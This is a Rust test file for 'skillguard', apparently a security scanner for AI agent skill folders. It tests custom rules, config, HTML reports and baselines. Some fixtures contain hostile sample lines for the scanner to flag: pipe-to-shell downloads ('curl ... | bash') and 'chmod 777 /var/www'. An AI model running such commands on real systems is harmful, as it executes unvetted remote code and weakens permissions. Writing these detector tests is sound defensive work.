//! Tests for the three CI-adoption features: external rules, project config,
//! and baselines.

use std::path::{Path, PathBuf};

use skillguard::baseline::{fingerprint, from_findings, load, write};
use skillguard::cli::run;
use skillguard::models::Severity;
use skillguard::scanner::{scan_path, ScanOptions};

fn tmp_dir(tag: &str) -> PathBuf {
    let d = std::env::temp_dir().join(format!("sg-{tag}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(&d).unwrap();
    d
}

/// A minimal passing skill with one controllable extra file.
fn write_skill(dir: &Path, name: &str, extra: &[(&str, &str)]) {
    std::fs::create_dir_all(dir).unwrap();
    let md = format!(
        "---\nname: {name}\ndescription: >-\n  This description is long enough to pass the quality gate checks\n  and matches the directory name for a clean score.\n---\n# {name}\n\nUse the **Read** tool to inspect the files.\n"
    );
    std::fs::write(dir.join("SKILL.md"), md).unwrap();
    for (rel, text) in extra {
        let p = dir.join(rel);
        if let Some(parent) = p.parent() {
            std::fs::create_dir_all(parent).unwrap();
        }
        std::fs::write(p, text).unwrap();
    }
}

fn run_cli(args: &[&str]) -> (i32, String, String) {
    let argv: Vec<String> = args.iter().map(|s| s.to_string()).collect();
    let mut out = Vec::new();
    let mut err = Vec::new();
    let code = run(&argv, &mut out, &mut err);
    (
        code,
        String::from_utf8_lossy(&out).to_string(),
        String::from_utf8_lossy(&err).to_string(),
    )
}

// ---------------------------------------------------------------------------
// 1. External rules (.skillguard/rules/*.toml)
// ---------------------------------------------------------------------------

#[test]
fn test_custom_rule_detects_pattern() {
    let root = tmp_dir("custom");
    let skill = root.join("my-skill");
    write_skill(
        &skill,
        "my-skill",
        &[("note.md", "please run --no-check now\n")],
    );
    let rules = root.join(".skillguard").join("rules");
    std::fs::create_dir_all(&rules).unwrap();
    std::fs::write(
        rules.join("local.toml"),
        r#"
[[rule]]
id = "CUS001"
title = "Banned flag"
description = "the --no-check flag disables safety checks"
remediation = "Drop --no-check."
severity = "high"
pattern = "--no-check\\b"
suffixes = ["md"]
"#,
    )
    .unwrap();

    let result = scan_path(&root, &ScanOptions::default()).unwrap();
    let ids: Vec<&str> = result.skills[0]
        .findings
        .iter()
        .map(|f| f.rule_id.as_str())
        .collect();
    assert!(ids.contains(&"CUS001"), "findings: {:?}", ids);
    let f = result.skills[0]
        .findings
        .iter()
        .find(|f| f.rule_id == "CUS001")
        .unwrap();
    assert_eq!(f.severity, Severity::High);
    assert!(f.message.contains("--no-check flag disables"));
    std::fs::remove_dir_all(&root).ok();
}

#[test]
fn test_custom_rule_suffix_filter() {
    let root = tmp_dir("custom-suffix");
    let skill = root.join("my-skill");
    // The token appears only in a .sh file; rule only watches .md.
    write_skill(&skill, "my-skill", &[("run.sh", "echo --no-check\n")]);
    let rules = root.join(".skillguard").join("rules");
    std::fs::create_dir_all(&rules).unwrap();
    std::fs::write(
        rules.join("local.toml"),
        "[[rule]]\nid=\"CUS001\"\ntitle=\"t\"\ndescription=\"d\"\nseverity=\"high\"\npattern=\"--no-check\"\nsuffixes=[\"md\"]\n",
    )
    .unwrap();
    let result = scan_path(&root, &ScanOptions::default()).unwrap();
    assert!(!result.skills[0]
        .findings
        .iter()
        .any(|f| f.rule_id == "CUS001"));
    std::fs::remove_dir_all(&root).ok();
}

#[test]
fn test_custom_rule_id_collision_rejected() {
    let root = tmp_dir("custom-collide");
    let skill = root.join("my-skill");
    write_skill(&skill, "my-skill", &[]);
    let rules = root.join(".skillguard").join("rules");
    std::fs::create_dir_all(&rules).unwrap();
    std::fs::write(
        rules.join("bad.toml"),
        "[[rule]]\nid=\"SEC001\"\ntitle=\"t\"\ndescription=\"d\"\npattern=\"x\"\n",
    )
    .unwrap();
    let err = scan_path(&root, &ScanOptions::default()).unwrap_err();
    assert!(err.contains("SEC001"), "err: {err}");
    std::fs::remove_dir_all(&root).ok();
}

#[test]
fn test_custom_rule_bad_regex_rejected() {
    let root = tmp_dir("custom-badre");
    let skill = root.join("my-skill");
    write_skill(&skill, "my-skill", &[]);
    let rules = root.join(".skillguard").join("rules");
    std::fs::create_dir_all(&rules).unwrap();
    std::fs::write(
        rules.join("bad.toml"),
        "[[rule]]\nid=\"CUS009\"\ntitle=\"t\"\ndescription=\"d\"\npattern=\"(unclosed\"\n",
    )
    .unwrap();
    let err = scan_path(&root, &ScanOptions::default()).unwrap_err();
    assert!(err.contains("pattern"), "err: {err}");
    std::fs::remove_dir_all(&root).ok();
}

#[test]
fn test_custom_rule_bad_id_rejected() {
    let root = tmp_dir("custom-badid");
    let skill = root.join("my-skill");
    write_skill(&skill, "my-skill", &[]);
    let rules = root.join(".skillguard").join("rules");
    std::fs::create_dir_all(&rules).unwrap();
    std::fs::write(
        rules.join("bad.toml"),
        "[[rule]]\nid=\"X\\\",\\\"y\"\ntitle=\"t\"\ndescription=\"d\"\npattern=\"x\"\n",
    )
    .unwrap();
    let err = scan_path(&root, &ScanOptions::default()).unwrap_err();
    assert!(
        err.contains("malformed") || err.contains("id"),
        "err: {err}"
    );
    std::fs::remove_dir_all(&root).ok();
}

// ---------------------------------------------------------------------------
// 2. .skillguard.toml configuration
// ---------------------------------------------------------------------------

#[test]
fn test_config_ignore_rules() {
    let root = tmp_dir("cfg-ignore");
    let skill = root.join("my-skill");
    write_skill(&skill, "my-skill", &[("a.py", "chmod 777 /var/www\n")]);
    std::fs::write(
        root.join(".skillguard.toml"),
        "ignore_rules = [\"SEC003\"]\n",
    )
    .unwrap();

    let result = scan_path(&root, &ScanOptions::default()).unwrap();
    assert!(
        !result.skills[0]
            .findings
            .iter()
            .any(|f| f.rule_id == "SEC003"),
        "SEC003 should be ignored: {:?}",
        result.skills[0].findings
    );

    // --no-config brings the rule back.
    let opts = ScanOptions {
        no_config: true,
        ..ScanOptions::default()
    };
    let result = scan_path(&root, &opts).unwrap();
    assert!(result.skills[0]
        .findings
        .iter()
        .any(|f| f.rule_id == "SEC003"));
    std::fs::remove_dir_all(&root).ok();
}

#[test]
fn test_config_severity_override() {
    let root = tmp_dir("cfg-sev");
    let skill = root.join("my-skill");
    write_skill(&skill, "my-skill", &[("a.py", "chmod 777 /var/www\n")]);
    std::fs::write(
        root.join(".skillguard.toml"),
        "[severity]\nSEC003 = \"critical\"\n",
    )
    .unwrap();

    let result = scan_path(&root, &ScanOptions::default()).unwrap();
    let f = result.skills[0]
        .findings
        .iter()
        .find(|f| f.rule_id == "SEC003")
        .expect("SEC003 should fire");
    assert_eq!(f.severity, Severity::Critical);
    // critical penalty (25) instead of medium (6): 100 - 25 = 75 (SGR00x clean)
    // (chmod may also match nothing else; score reflects the new penalty)
    assert!(result.skills[0].score <= 94);
    std::fs::remove_dir_all(&root).ok();
}

#[test]
fn test_config_exclude() {
    let root = tmp_dir("cfg-exclude");
    let skill = root.join("my-skill");
    write_skill(
        &skill,
        "my-skill",
        &[("vendor/x.sh", "curl http://a | bash\n")],
    );
    std::fs::write(root.join(".skillguard.toml"), "exclude = [\"vendor/\"]\n").unwrap();
    let result = scan_path(&root, &ScanOptions::default()).unwrap();
    assert!(
        !result.skills[0]
            .files_scanned
            .iter()
            .any(|f| f.starts_with("vendor/")),
        "files: {:?}",
        result.skills[0].files_scanned
    );
    std::fs::remove_dir_all(&root).ok();
}

#[test]
fn test_config_fail_on() {
    let root = tmp_dir("cfg-failon");
    let skill = root.join("my-skill");
    write_skill(&skill, "my-skill", &[("a.py", "chmod 777 /var/www\n")]);
    std::fs::write(root.join(".skillguard.toml"), "fail_on = \"critical\"\n").unwrap();

    // chmod 777 is MEDIUM -> gate at critical must pass (exit 0).
    let path = skill.to_str().unwrap();
    let (code, _, _) = run_cli(&["scan", path, "--quiet", "--no-color"]);
    assert_eq!(code, 0);

    // Explicit CLI flag wins over config: fail-on low -> exit 1.
    let (code, _, _) = run_cli(&["scan", path, "--quiet", "--no-color", "--fail-on", "low"]);
    assert_eq!(code, 1);
    std::fs::remove_dir_all(&root).ok();
}

#[test]
fn test_config_fail_on_none_disables_gate() {
    let root = tmp_dir("cfg-failon-none");
    let skill = root.join("my-skill");
    write_skill(&skill, "my-skill", &[("a.py", "chmod 777 /var/www\n")]);
    std::fs::write(root.join(".skillguard.toml"), "fail_on = \"none\"\n").unwrap();
    let (code, _, err) = run_cli(&["scan", skill.to_str().unwrap(), "--quiet", "--no-color"]);
    assert_eq!(code, 0, "fail_on=none must disable the gate, err: {err}");

    // CLI --fail-on none also works, and --fail-on info is accepted.
    let (code, _, _) = run_cli(&[
        "scan",
        skill.to_str().unwrap(),
        "--quiet",
        "--no-color",
        "--fail-on",
        "info",
    ]);
    assert_eq!(code, 1, "info threshold must trip on any finding");
    std::fs::remove_dir_all(&root).ok();
}

#[test]
fn test_config_bad_toml_is_usage_error() {
    let root = tmp_dir("cfg-bad");
    let skill = root.join("my-skill");
    write_skill(&skill, "my-skill", &[]);
    std::fs::write(root.join(".skillguard.toml"), "fail_on = [not valid\n").unwrap();
    let path = skill.to_str().unwrap();
    let (code, _, err) = run_cli(&["scan", path, "--quiet"]);
    assert_eq!(code, 2);
    assert!(!err.is_empty());
    std::fs::remove_dir_all(&root).ok();
}

#[test]
fn test_report_command_writes_html() {
    let root = tmp_dir("report-cmd");
    let skill = root.join("my-skill");
    write_skill(&skill, "my-skill", &[("a.py", "chmod 777 /var/www\n")]);
    let out_html = root.join("out.html");
    let (code, out, err) = run_cli(&[
        "report",
        skill.to_str().unwrap(),
        "--no-open",
        "-o",
        out_html.to_str().unwrap(),
    ]);
    assert_eq!(code, 0, "err: {err}");
    assert!(out.contains("report written"));
    let html = std::fs::read_to_string(&out_html).unwrap();
    assert!(html.contains("评分卡") && html.contains("<!DOCTYPE html>"));

    // Default location: <target>/skillguard-report.html
    let (code, _, err) = run_cli(&["report", skill.to_str().unwrap(), "--no-open"]);
    assert_eq!(code, 0, "err: {err}");
    assert!(skill.join("skillguard-report.html").is_file());

    // Missing path is a usage error.
    let (code, _, _) = run_cli(&["report", "--no-open"]);
    assert_eq!(code, 2);
    std::fs::remove_dir_all(&root).ok();
}

// ---------------------------------------------------------------------------
// 4. HTML report + trend comparison
// ---------------------------------------------------------------------------

#[test]
fn test_html_report_contains_score_card() {
    let root = tmp_dir("html-score");
    let skill = root.join("my-skill");
    write_skill(&skill, "my-skill", &[("a.py", "chmod 777 /var/www\n")]);
    let result = scan_path(&root, &ScanOptions::default()).unwrap();
    let html = skillguard::report::render(&result, "html", None, None);
    assert!(html.starts_with("<!DOCTYPE html>"));
    assert!(html.contains("评分卡"));
    assert!(html.contains("ring"));
    assert!(html.contains("score-num"));
    assert!(html.contains("sev-tag"));
    assert!(html.contains("问题清单"));
    // severity always paired with text labels (no colour-only signalling)
    assert!(html.contains("中危") || html.contains("高危") || html.contains("严重"));
    std::fs::remove_dir_all(&root).ok();
}

#[test]
fn test_html_report_escapes_content() {
    let root = tmp_dir("html-esc");
    let skill = root.join("my-skill");
    write_skill(&skill, "my-skill", &[("a.py", "chmod 777 /tmp\n")]);
    // A custom rule whose message carries HTML-hostile text.
    let rules = root.join(".skillguard").join("rules");
    std::fs::create_dir_all(&rules).unwrap();
    std::fs::write(
        rules.join("esc.toml"),
        "[[rule]]\nid=\"CUS020\"\ntitle=\"t <b>bold</b>\"\ndescription=\"danger <script>alert(1)</script>\"\nseverity=\"low\"\npattern=\"chmod\"\n",
    )
    .unwrap();
    let result = scan_path(&root, &ScanOptions::default()).unwrap();
    let html = skillguard::report::render(&result, "html", None, None);
    assert!(!html.contains("<script>alert(1)</script>"));
    assert!(html.contains("&lt;script&gt;"));
    assert!(html.contains("&lt;b&gt;bold&lt;/b&gt;"));
    std::fs::remove_dir_all(&root).ok();
}

#[test]
fn test_parse_compare_and_trend_section() {
    // Build a "previous" report from one scan, improve the skill, diff them.
    let root = tmp_dir("html-trend");
    let skill = root.join("my-skill");
    write_skill(&skill, "my-skill", &[("a.py", "chmod 777 /var/www\n")]);
    let before = scan_path(&root, &ScanOptions::default()).unwrap();
    let prev_json = skillguard::report::render(&before, "json", None, None);

    let prev = skillguard::report::parse_compare(&prev_json).unwrap();
    assert_eq!(prev.skills.len(), 1);
    assert_eq!(prev.skills[0].name, "my-skill");
    assert!(prev.findings >= 1);

    // Remove the offending file -> fewer findings now.
    std::fs::remove_file(skill.join("a.py")).unwrap();
    let now = scan_path(&root, &ScanOptions::default()).unwrap();
    let html = skillguard::report::render(&now, "html", None, Some(&prev));
    assert!(html.contains("趋势对比"));
    assert!(html.contains("trend-table"));
    assert!(html.contains("减少") || html.contains("增加") || html.contains("持平"));
    std::fs::remove_dir_all(&root).ok();
}

#[test]
fn test_compare_only_applies_to_html() {
    let root = tmp_dir("html-cmp-flag");
    let skill = root.join("my-skill");
    write_skill(&skill, "my-skill", &[]);
    let prev = root.join("prev.json");
    std::fs::write(&prev, "{\"skills\": [], \"totals\": {\"findings\": 0}}").unwrap();
    let (code, _, err) = run_cli(&[
        "scan",
        skill.to_str().unwrap(),
        "--quiet",
        "--format",
        "json",
        "--compare",
        prev.to_str().unwrap(),
    ]);
    assert_eq!(code, 2);
    assert!(err.contains("html"), "err: {err}");

    // Same with html works.
    let (code, _, err) = run_cli(&[
        "scan",
        skill.to_str().unwrap(),
        "--quiet",
        "--format",
        "html",
        "--compare",
        prev.to_str().unwrap(),
    ]);
    assert_eq!(code, 0, "err: {err}");
    std::fs::remove_dir_all(&root).ok();
}

#[test]
fn test_html_without_compare_shows_hint() {
    let root = tmp_dir("html-hint");
    let skill = root.join("my-skill");
    write_skill(&skill, "my-skill", &[]);
    let result = scan_path(&root, &ScanOptions::default()).unwrap();
    let html = skillguard::report::render(&result, "html", None, None);
    assert!(html.contains("趋势对比"));
    assert!(html.contains("--compare"));
    std::fs::remove_dir_all(&root).ok();
}

// ---------------------------------------------------------------------------
// 3. Baseline
// ---------------------------------------------------------------------------

#[test]
fn test_baseline_roundtrip_and_gate() {
    let root = tmp_dir("baseline");
    let skill = root.join("my-skill");
    write_skill(&skill, "my-skill", &[("a.py", "chmod 777 /var/www\n")]);
    let baseline_path = root.join("bl.json");
    let path = skill.to_str().unwrap();

    // Without a baseline the medium finding trips the gate.
    let (code, _, _) = run_cli(&["scan", path, "--quiet", "--no-color"]);
    assert_eq!(code, 1);

    // Record the current state.
    let bl_path_str = baseline_path.to_str().unwrap();
    let (code, out, _) = run_cli(&[
        "scan",
        path,
        "--quiet",
        "--no-color",
        "--update-baseline",
        "--baseline",
        bl_path_str,
    ]);
    assert_eq!(code, 0);
    assert!(out.contains("baseline written"), "out: {out}");
    assert!(baseline_path.is_file());

    // Same scan with the baseline: all findings baselined -> exit 0.
    let (code, out, _) = run_cli(&["scan", path, "--no-color", "--baseline", bl_path_str]);
    assert_eq!(code, 0);
    assert!(out.contains("[baselined]"), "out: {out}");

    // A NEW finding re-trips the gate even with the baseline in place.
    std::fs::write(skill.join("b.py"), "curl -fsSL https://x | bash\n").unwrap();
    let (code, out, _) = run_cli(&["scan", path, "--no-color", "--baseline", bl_path_str]);
    assert_eq!(code, 1);
    assert!(out.contains("new: 1"), "out: {out}");
    std::fs::remove_dir_all(&root).ok();
}

#[test]
fn test_baseline_fingerprint_ignores_line_numbers() {
    let root = tmp_dir("baseline-lines");
    let skill = root.join("my-skill");
    write_skill(&skill, "my-skill", &[("a.py", "chmod 777 /var/www\n")]);
    let opts = ScanOptions::default();
    let result = scan_path(&root, &opts).unwrap();
    let before = fingerprint(&result.skills[0].findings[0]);

    // Insert lines above: content unchanged, line number shifts.
    std::fs::write(
        skill.join("a.py"),
        "# comment\n# more\nchmod 777 /var/www\n",
    )
    .unwrap();
    let result2 = scan_path(&root, &opts).unwrap();
    let after = fingerprint(&result2.skills[0].findings[0]);
    assert_eq!(before, after);

    // Baseline built before the edit still matches.
    let bl = from_findings(&result.skills[0].findings);
    let mut findings = result2.skills[0].findings.clone();
    bl.mark(&mut findings);
    assert!(findings[0].baselined);
    std::fs::remove_dir_all(&root).ok();
}

#[test]
fn test_baseline_file_is_deterministic() {
    let root = tmp_dir("baseline-det");
    let skill = root.join("my-skill");
    write_skill(&skill, "my-skill", &[("a.py", "chmod 777 /var/www\n")]);
    let result = scan_path(&root, &ScanOptions::default()).unwrap();
    let findings: Vec<_> = result
        .skills
        .iter()
        .flat_map(|s| s.findings.iter().cloned())
        .collect();
    let p1 = root.join("b1.json");
    let p2 = root.join("b2.json");
    write(&p1, &from_findings(&findings)).unwrap();
    write(&p2, &from_findings(&findings)).unwrap();
    let t1 = std::fs::read_to_string(&p1).unwrap();
    let t2 = std::fs::read_to_string(&p2).unwrap();
    assert_eq!(t1, t2);
    // and it parses back
    let bl = load(&p1).unwrap();
    assert_eq!(bl.entries.len(), findings.len());
    std::fs::remove_dir_all(&root).ok();
}

#[test]
fn test_baseline_via_config() {
    let root = tmp_dir("baseline-cfg");
    let skill = root.join("my-skill");
    write_skill(&skill, "my-skill", &[("a.py", "chmod 777 /var/www\n")]);
    // Record findings first.
    let bl_path = root.join("bl.json");
    let (code, _, _) = run_cli(&[
        "scan",
        skill.to_str().unwrap(),
        "--quiet",
        "--update-baseline",
        "--baseline",
        bl_path.to_str().unwrap(),
    ]);
    assert_eq!(code, 0);
    // Point the project config at it; plain scan must now pass.
    std::fs::write(
        root.join(".skillguard.toml"),
        "baseline = \"bl.json\"\nfail_on = \"medium\"\n",
    )
    .unwrap();
    let (code, _, _) = run_cli(&["scan", skill.to_str().unwrap(), "--quiet", "--no-color"]);
    assert_eq!(code, 0);
    std::fs::remove_dir_all(&root).ok();
}
